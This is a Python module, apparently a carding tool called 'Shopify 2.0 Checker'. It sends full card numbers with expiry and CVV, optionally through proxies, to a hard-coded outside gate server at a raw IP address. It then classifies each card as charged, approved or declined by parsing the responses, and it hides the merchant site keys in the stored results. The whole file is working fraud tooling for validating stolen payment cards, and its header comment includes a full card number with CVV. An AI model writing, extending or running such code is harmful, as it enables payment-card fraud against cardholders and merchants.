# shopify2.py — Shopify 2.0 Checker (93.127.166.11:8081)
#
# Real API response shape:
#   {
#     "Approved": "False",
#     "CC": "4970498738130891|05|2030|063",
#     "Charged": "False",
#     "Currency": "USD",
#     "Gate": "Shopify Payments",
#     "Price": "16.46 USD",
#     "Receipt": "",
#     "Response": "CARD_DECLINED",
#     "Time": "12.2s"
#   }
#
# Returns dict:
#   {
#     "outcome": "charged" | "approved" | "declined" | "error",
#     "message": "CARD_DECLINED",
#     "card": "4970498738130891|05|2030|063",
#     "amount": "16.46 USD",
#     "currency": "USD",
#     "time": "12.2s",
#     "receipt": "",
#     "raw_response": {...}
#   }

import json
import re
import urllib.parse

import aiohttp

API_BASE = "http://93.127.166.11:8081/"


# ────────────────────────────────────────────────────────────────────────
# HTTP
# ────────────────────────────────────────────────────────────────────────
async def _get(url, timeout=90):
    async with aiohttp.ClientSession() as s:
        async with s.get(url, ssl=False, timeout=timeout) as r:
            return await r.text()


# ────────────────────────────────────────────────────────────────────────
# FIELD PICKER — case-insensitive multi-key
# ────────────────────────────────────────────────────────────────────────
def _pick(data, *keys):
    """
    Look up keys across casing variants (as-is, lower, capitalize, upper).
    Skips None / empty / 'False' / 'false' / 'null' string values.
    Returns first hit, or '' if none.
    """
    if not isinstance(data, dict):
        return ""
    for k in keys:
        for vk in (k, k.lower(), k.capitalize(), k.upper()):
            v = data.get(vk)
            if v is None:
                continue
            sv = str(v).strip()
            if sv in ("", "None", "null", "False", "false"):
                continue
            return v
    return ""


def _bool_flag(data, *keys):
    """Return True only if a boolean-ish key equals 'true'/'1'/'yes'."""
    if not isinstance(data, dict):
        return False
    for k in keys:
        for vk in (k, k.lower(), k.capitalize(), k.upper()):
            v = data.get(vk)
            if v is None:
                continue
            sv = str(v).strip().lower()
            if sv in ("true", "1", "yes", "y"):
                return True
    return False


# ────────────────────────────────────────────────────────────────────────
# AMOUNT NORMALISER
# ────────────────────────────────────────────────────────────────────────
_CURRENCY_MAP = {
    "usd": "USD", "$": "USD", "dollar": "USD", "dollars": "USD",
    "eur": "EUR", "€": "EUR", "euro": "EUR", "euros": "EUR",
    "gbp": "GBP", "£": "GBP", "pound": "GBP",
    "inr": "INR", "₹": "INR", "rs": "INR", "rs.": "INR", "rupee": "INR",
    "jpy": "JPY", "¥": "JPY", "yen": "JPY",
    "pln": "PLN", "zł": "PLN",
}


def _normalise_amount(raw, currency_field=""):
    """
    Input  "16.46 USD"   → "16.46 USD"
    Input  "16.46$"      → "16.46 USD"
    Input  "$16.46"      → "16.46 USD"
    Input  "16.46"       → "16.46 USD"  (currency_field used)
    Input  ""            → "N/A USD"
    """
    if raw is None:
        raw = ""
    s = str(raw).strip()

    cur_field = str(currency_field or "").strip().upper()
    fallback_cur = cur_field if cur_field in (
        "USD", "EUR", "GBP", "INR", "JPY", "PLN") else "USD"

    if not s:
        return f"N/A {fallback_cur}"

    num_match = re.search(r"(\d+(?:[.,]\d+)?)", s)
    if not num_match:
        return s
    num = num_match.group(1).replace(",", ".")

    cur = ""
    up = s.upper()
    for token, code in _CURRENCY_MAP.items():
        if token.upper() in up or token in s:
            cur = code
            break
    if not cur:
        cur = fallback_cur
    return f"{num} {cur}"


# ────────────────────────────────────────────────────────────────────────
# OUTCOME CLASSIFIER
# ────────────────────────────────────────────────────────────────────────
def _classify(data, text):
    up = (text or "").upper()

    # 1) boolean flags highest priority
    if isinstance(data, dict):
        if _bool_flag(data, "Charged"):
            return "charged"
        if _bool_flag(data, "Approved"):
            return "approved"

    # 2) string status fallbacks
    if any(k in up for k in ("DECLINED", "DECLINE", "NOT APPROVED",
                             "FAILED", "ERROR", "DO NOT HONOR")):
        return "declined"
    if any(k in up for k in ("CHARGED", "ORDER_PAID", "ORDER_PLACED",
                             "SUCCESS", "THANK")):
        return "charged"
    if any(k in up for k in ("APPROVED", "INSUFFICIENT", "CVV", "3DS",
                             "AUTHENTICATION", "OTP")):
        return "approved"
    return "declined"


# ────────────────────────────────────────────────────────────────────────
# MAIN CHECK
# ────────────────────────────────────────────────────────────────────────
async def check(card, proxy=""):
    """
    card  : '4111111111111111|01|25|123'
    proxy : 'host:port:user:pass'  (optional)
    """
    query = card
    if proxy:
        query += f"&proxy={urllib.parse.quote(proxy, safe='')}"
    url = f"{API_BASE}?{query}"

    try:
        text = await _get(url)
    except Exception as e:
        return {
            "outcome": "error",
            "message": str(e)[:120],
            "card": card,
            "amount": "N/A USD",
            "currency": "USD",
            "time": "",
            "receipt": "",
            "raw_response": {"error": str(e)[:200]},
        }

    try:
        data = json.loads(text)
    except Exception:
        data = None

    if isinstance(data, dict):
        msg = str(_pick(data, "Response", "Message", "Status", "Result", "Error") or "").strip()
        raw_price = _pick(data, "Price", "Amount", "Total", "Amount_USD")
        currency = str(_pick(data, "Currency") or "").strip().upper()
        elapsed = str(_pick(data, "Time") or "").strip()
        receipt = str(_pick(data, "Receipt") or "").strip()
    else:
        msg = (text or "").strip()[:300]
        raw_price = ""
        currency = "USD"
        elapsed = ""
        receipt = ""

    amount = _normalise_amount(raw_price, currency)
    outcome = _classify(data, msg + " " + (text or ""))

    # Strip site/url keys from raw before storing
    safe = dict(data) if isinstance(data, dict) else {"raw": text[:800]}
    for k in ("site", "shopify_site", "url", "store", "domain", "host"):
        safe.pop(k, None)

    return {
        "outcome": outcome,
        "message": msg or "No response",
        "card": card,
        "amount": amount,
        "currency": currency or "USD",
        "time": elapsed,
        "receipt": receipt,
        "raw_response": safe,
    }